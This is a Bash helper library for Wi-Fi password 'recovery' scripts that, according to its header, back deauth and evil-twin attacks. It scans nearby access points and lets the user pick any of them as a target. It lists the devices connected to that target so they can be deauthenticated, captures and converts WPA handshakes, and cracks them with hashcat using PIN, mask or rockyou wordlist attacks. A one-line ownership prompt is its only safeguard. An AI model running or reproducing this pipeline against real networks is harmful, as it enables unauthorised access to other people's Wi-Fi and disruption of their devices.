#!/usr/bin/env bash
#
# lib.sh — shared stages for the local Wi-Fi recovery scripts.
# Sourced by air-recover.sh (deauth method) and hotspot.sh (evil-twin method).
# Not meant to be run on its own.
#
# FOR RECOVERING THE PASSWORD OF A NETWORK YOU OWN / ARE AUTHORISED TO TEST.
#
set -Eeuo pipefail

# ---- tunables (override via environment) ------------------------------------
IFACE="${IFACE:-wlp1s0}"                 # base wireless interface
OUT="${OUT:-$(cd "$(dirname "${BASH_SOURCE[1]:-$0}")" && pwd)}"  # output = the calling script's dir
SCAN_SECS="${SCAN_SECS:-15}"             # network-scan duration
CLIENT_SCAN_SECS="${CLIENT_SCAN_SECS:-10}" # client/station enumeration duration
CAP_ROUNDS="${CAP_ROUNDS:-12}"           # handshake-capture attempts
ROUND_SECS="${ROUND_SECS:-8}"            # seconds per capture round
PWLEN_DEFAULT="${PWLEN_DEFAULT:-8}"      # default numeric password length

# pick the first wordlist that actually exists as the prompt's default; you can
# always type any other path at the prompt (or set WORDLIST_DEFAULT yourself).
_find_wordlist() {
    local c
    for c in /usr/share/wordlists/rockyou.txt /usr/share/seclists/Passwords/rockyou.txt \
             /usr/share/hashcat/wordlists/rockyou.txt "$HOME/rockyou.txt" \
             "$HOME/wordlists/rockyou.txt"; do
        [[ -r "$c" ]] && { printf '%s' "$c"; return; }
    done
    printf '%s' "/usr/share/wordlists/rockyou.txt"   # fallback shown in the prompt
}
WORDLIST_DEFAULT="${WORDLIST_DEFAULT:-$(_find_wordlist)}"

# expand a leading ~ to $HOME so pasted paths like ~/wordlists/x.txt work.
_expand_path() { local p="$1"; printf '%s' "${p/#\~/$HOME}"; }

# ---- shared state -----------------------------------------------------------
MON_IFACE="" ; DEAUTH_MON="" ; TMP="" ; SESSION="" ; PCAP="" ; HC22000=""
BSSID="" ; CHANNEL="" ; ESSID="" ; SAFE_ESSID="" ; CAP=""
CLIENT_COUNT=0
declare -a PIDS=() ; declare -a CLIENTS=()

log()  { printf '\n\033[1;36m[%s]\033[0m %s\n' "$(date +%H:%M:%S)" "$*"; }
die()  { printf '\n\033[1;31mERROR:\033[0m %s\n' "$*" >&2; exit 1; }
ask()  { local a; read -rp $'\n'"$1"' [y/N] ' a; [[ "$a" =~ ^[Yy]$ ]]; }

# ---- progress UI ------------------------------------------------------------
# A small animated "..." (like a think-indicator) so a wait never looks frozen,
# instead of a static cursor block sitting on a blank line.
_DOTS=('   ' '.  ' '.. ' '...')

# countdown SECS [label] — tick SECS..1 down in real time, in place, with dots.
# One whole second per decrement (4 dot-frames x 0.25s). Honours a global
# STOP=1 (set by wireshark.sh on Ctrl+C) to bail out immediately.
countdown() {
    local secs="$1" label="${2:-waiting}" t f
    # not a terminal (piped/logged)? skip the redraws, just wait quietly.
    if [ ! -t 1 ]; then log "$label (${secs}s)..."; sleep "$secs" || true; return 0; fi
    t="$secs"
    while [ "$t" -gt 0 ]; do
        for f in 0 1 2 3; do
            [ "${STOP:-0}" = 1 ] && { printf '\r\033[K'; return 0; }
            printf '\r\033[1;36m  %s\033[0m \033[1m%2ds\033[0m%s ' "$label" "$t" "${_DOTS[$f]}"
            sleep 0.25 || true
        done
        t=$((t - 1))
    done
    printf '\r\033[K'
}

# spin PID [label] — animated dots while PID runs, for indeterminate waits
# (a background scan/convert of unknown duration). Returns PID's exit status.
spin() {
    local pid="$1" label="${2:-working}" i=0 rc=0
    # not a terminal? just wait for the job, no animation.
    if [ ! -t 1 ]; then log "$label..."; wait "$pid" 2>/dev/null || rc=$?; return "$rc"; fi
    while kill -0 "$pid" 2>/dev/null; do
        [ "${STOP:-0}" = 1 ] && break
        printf '\r\033[1;36m  %s\033[0m%s ' "$label" "${_DOTS[$((i % 4))]}"
        i=$((i + 1)); sleep 0.25 || true
    done
    wait "$pid" 2>/dev/null || rc=$?
    printf '\r\033[K'
    return "$rc"
}

# kill our background jobs and restore the radio(s); wired to the caller's traps.
cleanup() {
    local p
    for p in "${PIDS[@]:-}"; do [[ -n "$p" ]] && sudo kill "$p" 2>/dev/null || true; done
    [[ -n "$TMP" ]] && rm -f "$TMP" "$TMP"-*.csv 2>/dev/null || true
    if [[ -n "$MON_IFACE" ]]; then
        log "Restoring wireless interface(s) to managed mode..."
        sudo airmon-ng stop "$MON_IFACE" >/dev/null 2>&1 || true
        [[ -n "$DEAUTH_MON" ]] && sudo airmon-ng stop "$DEAUTH_MON" >/dev/null 2>&1 || true
        sudo systemctl restart NetworkManager >/dev/null 2>&1 || true
    fi
}

need() { local c; for c in "$@"; do command -v "$c" >/dev/null || die "missing dependency: $c"; done; }

confirm_authorised() {
    log "This tool is for recovering YOUR OWN Wi-Fi password only."
    ask "Confirm you own / are authorised to test this network?" || die "aborted by user"
}

# start_monitor <base-iface> -> prints the monitor interface name
start_monitor() {
    local base="$1" mon
    sudo airmon-ng start "$base" >/dev/null
    if   [[ -e "/sys/class/net/${base}mon" ]]; then mon="${base}mon"
    elif [[ -e "/sys/class/net/${base}"    ]]; then mon="$base"
    else mon="$(iw dev 2>/dev/null | awk '/Interface/{print $2}' | grep -m1 mon || true)"; fi
    [[ -n "$mon" && -e "/sys/class/net/$mon" ]] || die "could not determine monitor interface for $base"
    printf '%s' "$mon"
}

# scan with MON_IFACE, list the 10 strongest APs, let the user pick one.
# sets BSSID CHANNEL ESSID SAFE_ESSID SESSION CAP HC22000
scan_and_select() {
    log "Scanning for ${SCAN_SECS}s..."
    TMP="$(mktemp)"
    sudo timeout "$SCAN_SECS" airodump-ng \
        --output-format csv --write "$TMP" "$MON_IFACE" >/dev/null 2>&1 &
    local scan_pid=$!
    countdown "$SCAN_SECS" "Scanning networks"
    wait "$scan_pid" 2>/dev/null || true
    local csv="$TMP-01.csv"
    [[ -s "$csv" ]] || die "no scan results (is the adapter working?)"

    mapfile -t NETS < <(awk -F',' '
        /Station MAC/ { exit }
        NF >= 14 && $1 ~ /^ *([0-9A-Fa-f]{2}:){5}/ {
            for (i=1;i<=14;i++) gsub(/^ +| +$/,"",$i)
            if ($4 ~ /^[0-9]+$/)
                printf "%d\t%s\t%s\t%s\n", ($9==""?-99:$9), $1, $4, ($14==""?"<hidden>":$14)
        }' "$csv" | sort -t$'\t' -k1 -rn | head -10)
    [[ "${#NETS[@]}" -gt 0 ]] || die "no networks found"

    printf '\n  %-3s %-18s %-4s %-6s %s\n' "#" "BSSID" "CH" "PWR" "ESSID"
    printf '  %s\n' "------------------------------------------------------------"
    local i=1 n
    for n in "${NETS[@]}"; do
        IFS=$'\t' read -r pwr bssid ch essid <<< "$n"
        printf '  %-3s %-18s %-4s %-6s %s\n' "$i" "$bssid" "$ch" "$pwr" "$essid"
        ((i++))
    done

    local sel
    read -rp $'\nPick a network number: ' sel
    [[ "$sel" =~ ^[0-9]+$ && "$sel" -ge 1 && "$sel" -le "${#NETS[@]}" ]] || die "invalid selection"
    IFS=$'\t' read -r _ BSSID CHANNEL ESSID <<< "${NETS[$((sel-1))]}"
    log "Target: $ESSID  ($BSSID, ch $CHANNEL)"

    SAFE_ESSID="$(tr -cd '[:alnum:]_.-' <<< "$ESSID")"; SAFE_ESSID="${SAFE_ESSID:-target}"
    SESSION="$OUT"
    CAP="$SESSION/${SAFE_ESSID}_handshake"
    HC22000="$SESSION/${SAFE_ESSID}_handshake.hc22000"
    rm -f "$CAP"-*.cap "$HC22000" 2>/dev/null || true   # clear stale files for this ESSID
}

# count_clients — short targeted scan that enumerates the stations currently
# associated with the chosen AP, so you know whether a deauth has anything to
# kick before you spend rounds on it.
# Populates CLIENTS (station MACs) and CLIENT_COUNT.
count_clients() {
    local secs="${1:-$CLIENT_SCAN_SECS}" tmp csv
    log "Counting devices connected to '$ESSID' ($BSSID, ch $CHANNEL) over ${secs}s..."
    tmp="$(mktemp)"
    sudo timeout "$secs" airodump-ng --bssid "$BSSID" --channel "$CHANNEL" \
        --output-format csv --write "$tmp" "$MON_IFACE" >/dev/null 2>&1 &
    local cc_pid=$!
    countdown "$secs" "Counting devices"
    wait "$cc_pid" 2>/dev/null || true
    csv="$tmp-01.csv"
    CLIENTS=() ; CLIENT_COUNT=0
    if [[ -s "$csv" ]]; then
        mapfile -t CLIENTS < <(awk -F',' -v bssid="$BSSID" '
            f && NF >= 6 {
                gsub(/^ +| +$/,"",$1); gsub(/^ +| +$/,"",$6)
                if (toupper($6) == toupper(bssid) && $1 ~ /^([0-9A-Fa-f]{2}:){5}/)
                    print $1
            }
            /Station MAC/ { f = 1 }
        ' "$csv")
    fi
    rm -f "$tmp" "$tmp"-*.csv 2>/dev/null || true
    CLIENT_COUNT="${#CLIENTS[@]}"

    if [[ "$CLIENT_COUNT" -eq 0 ]]; then
        log "No connected devices seen on '$ESSID' in ${secs}s."
        log "A deauth can only force a handshake when a device is connected — with"
        log "zero clients the capture rounds will almost certainly find nothing."
    else
        log "$CLIENT_COUNT device(s) connected to '$ESSID' ($BSSID):"
        local c; for c in "${CLIENTS[@]}"; do printf '      \033[1;33m- %s\033[0m\n' "$c"; done
    fi
}

# have_handshake <capfile> -> 0 if it holds usable EAPOL/PMKID for cracking.
# Uses hcxpcapngtool so it also detects evil-twin M1+M2 half-handshakes.
have_handshake() {
    local cap="$1" t; [[ -s "$cap" ]] || return 1
    t="$(mktemp)"
    hcxpcapngtool -o "$t" "$cap" >/dev/null 2>&1 || true
    local ok=1; [[ -s "$t" ]] && ok=0
    rm -f "$t"; return "$ok"
}

# gate 1 — ask before converting PCAP to HC22000. returns non-zero if declined.
convert_gate() {
    ask "Convert the capture to hashcat .hc22000 format?" || { log "Stopping. Capture kept at: $PCAP"; return 1; }
    hcxpcapngtool -o "$HC22000" "$PCAP" >/dev/null 2>&1 &
    spin $! "Converting capture" || true
    [[ -s "$HC22000" ]] || die "conversion produced no usable hash (handshake may be incomplete)"
    log "Wrote: $HC22000"
}

_run_hashcat() { log "Running: hashcat -m 22000 $*"; hashcat -m 22000 "$@" --status || true; }

# gate 2 — ask before cracking, then offer an attack strategy.
crack_gate() {
    ask "Brute-force the hash now with hashcat?" || { log "Stopping. Hash kept at: $HC22000"; return 0; }

    cat <<EOF

  Attack strategy:
    1) Numeric PIN       - all digits, length you choose (default $PWLEN_DEFAULT)
    2) Custom mask       - pin the parts you remember, e.g. 2024?d?d?d?d
                           tokens: ?d digit  ?l lower  ?u upper  ?s symbol  ?a any
    3) Wordlist + rules  - e.g. rockyou.txt, with an optional hashcat rule file
EOF
    local choice; read -rp "  Choose [1]: " choice; choice="${choice:-1}"
    case "$choice" in
        1)  local len; read -rp "  Digits [$PWLEN_DEFAULT]: " len
            [[ "$len" =~ ^[0-9]+$ ]] || len="$PWLEN_DEFAULT"
            _run_hashcat -a 3 "$HC22000" "$(printf '?d%.0s' $(seq 1 "$len"))" ;;
        2)  local mask; read -rp "  Mask: " mask
            [[ -n "$mask" ]] || die "empty mask"
            _run_hashcat -a 3 "$HC22000" "$mask" ;;
        3)  local wl rule
            while :; do
                read -rp "  Wordlist path [$WORDLIST_DEFAULT]: " wl; wl="${wl:-$WORDLIST_DEFAULT}"
                wl="$(_expand_path "$wl")"
                [[ -r "$wl" ]] && break
                printf '  not readable: %s — type another path.\n' "$wl"
            done
            read -rp "  Rule file (blank = none): " rule; rule="$(_expand_path "$rule")"
            if [[ -n "$rule" ]]; then
                [[ -r "$rule" ]] || die "rule file not readable: $rule"
                _run_hashcat -a 0 "$HC22000" "$wl" -r "$rule"
            else
                _run_hashcat -a 0 "$HC22000" "$wl"
            fi ;;
        *)  die "invalid choice" ;;
    esac

    log "Recovered password(s):"
    hashcat -m 22000 "$HC22000" --show 2>/dev/null || true
}
